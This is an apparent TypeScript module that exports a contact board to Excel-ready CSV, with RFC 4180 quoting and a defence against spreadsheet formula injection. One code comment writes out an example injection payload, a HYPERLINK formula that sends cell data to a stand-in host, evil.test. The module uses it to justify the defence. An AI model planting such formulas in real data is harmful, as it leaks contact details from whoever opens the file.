import type { Contact } from "@/lib/types";

// CSV export (pure). Excel opens CSV natively, so this needs no spreadsheet
// library — consistent with the rest of the codebase hand-rolling its clients
// rather than pulling in an SDK.
//
// Columns deliberately use the header names lib/import-csv.ts already
// recognises, so an exported file can be edited and imported straight back.
// The extra columns beyond that set (stage, tags, dates) are ignored on import
// rather than breaking it.

/**
 * Neutralise spreadsheet formula injection.
 *
 * This matters more here than in most apps: a contact's name and company can
 * arrive from a prospect's own Gmail display name, from the LinkedIn capture
 * extension, or from a CSV someone else produced — none of it written by the
 * person who will open the file. Excel and Sheets execute any cell beginning
 * `=`, `+`, `-`, `@`, or a lone tab/CR, so a lead calling themselves
 * `=HYPERLINK("http://evil.test?"&A1,"Invoice")` would run on open and could
 * exfiltrate the rest of the row.
 *
 * Prefixing with an apostrophe forces the cell to be read as text. The
 * apostrophe is not shown by Excel once parsed.
 */
export function neutralizeFormula(value: string): string {
  return /^[=+\-@\t\r]/.test(value) ? `'${value}` : value;
}

/** Quote a single field per RFC 4180, after making it inert. */
export function escapeCsvCell(value: unknown): string {
  if (value === null || value === undefined) return "";
  const raw = Array.isArray(value) ? value.join(" ") : String(value);
  const safe = neutralizeFormula(raw);
  // Quote when the value contains a delimiter, a quote, or a newline — and
  // double any embedded quotes, which is how RFC 4180 escapes them.
  return /[",\r\n]/.test(safe) ? `"${safe.replace(/"/g, '""')}"` : safe;
}

/** Rows → CSV text. CRLF line endings, which is what Excel expects. */
export function toCsv(headers: string[], rows: unknown[][]): string {
  const lines = [headers.map(escapeCsvCell).join(",")];
  for (const row of rows) lines.push(row.map(escapeCsvCell).join(","));
  return lines.join("\r\n");
}

/** Excel assumes the system codepage unless a CSV opens with a UTF-8 BOM —
 *  without it, an accented name or an emoji digest renders as mojibake. */
export const UTF8_BOM = "﻿";

/** ISO date, or empty. Kept as a plain date-time string rather than a locale
 *  format so it sorts correctly as text and doesn't depend on the exporter's
 *  machine. */
function isoOrBlank(value: string | null): string {
  if (!value) return "";
  const d = new Date(value);
  return isNaN(d.getTime()) ? "" : d.toISOString().slice(0, 16).replace("T", " ");
}

export const CONTACT_EXPORT_HEADERS = [
  // These seven round-trip through lib/import-csv.ts.
  "name",
  "company",
  "title",
  "email",
  "linkedin url",
  "channel",
  "note",
  // Context for reading in a spreadsheet; ignored if imported back.
  "stage",
  "tags",
  "unread",
  "last activity",
  "next meeting",
  "snoozed until",
];

const STAGE_LABELS: Record<string, string> = {
  queued: "Queued",
  contacted: "Reached out",
  replied: "Replied",
  meeting: "In talks",
  won: "Closed",
};

/** One board → a CSV a human can read and Excel can open. */
export function contactsToCsv(contacts: Contact[]): string {
  const rows = contacts.map((c) => [
    c.name,
    c.company ?? "",
    c.role_title ?? "",
    c.email ?? "",
    c.linkedin_url ?? "",
    c.channel,
    c.digest ?? "",
    STAGE_LABELS[c.stage] ?? c.stage,
    (c.tags ?? []).join(" "),
    c.unread ? "yes" : "",
    isoOrBlank(c.last_activity_at),
    isoOrBlank(c.next_meeting_at),
    isoOrBlank(c.snooze_until),
  ]);
  return UTF8_BOM + toCsv(CONTACT_EXPORT_HEADERS, rows);
}

/** `slid-alice-2026-07-31.csv` — dated, so repeated exports don't overwrite. */
export function exportFilename(ownerName: string | null, now = new Date()): string {
  const who = (ownerName ?? "board").toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/^-|-$/g, "") || "board";
  return `slid-${who}-${now.toISOString().slice(0, 10)}.csv`;
}
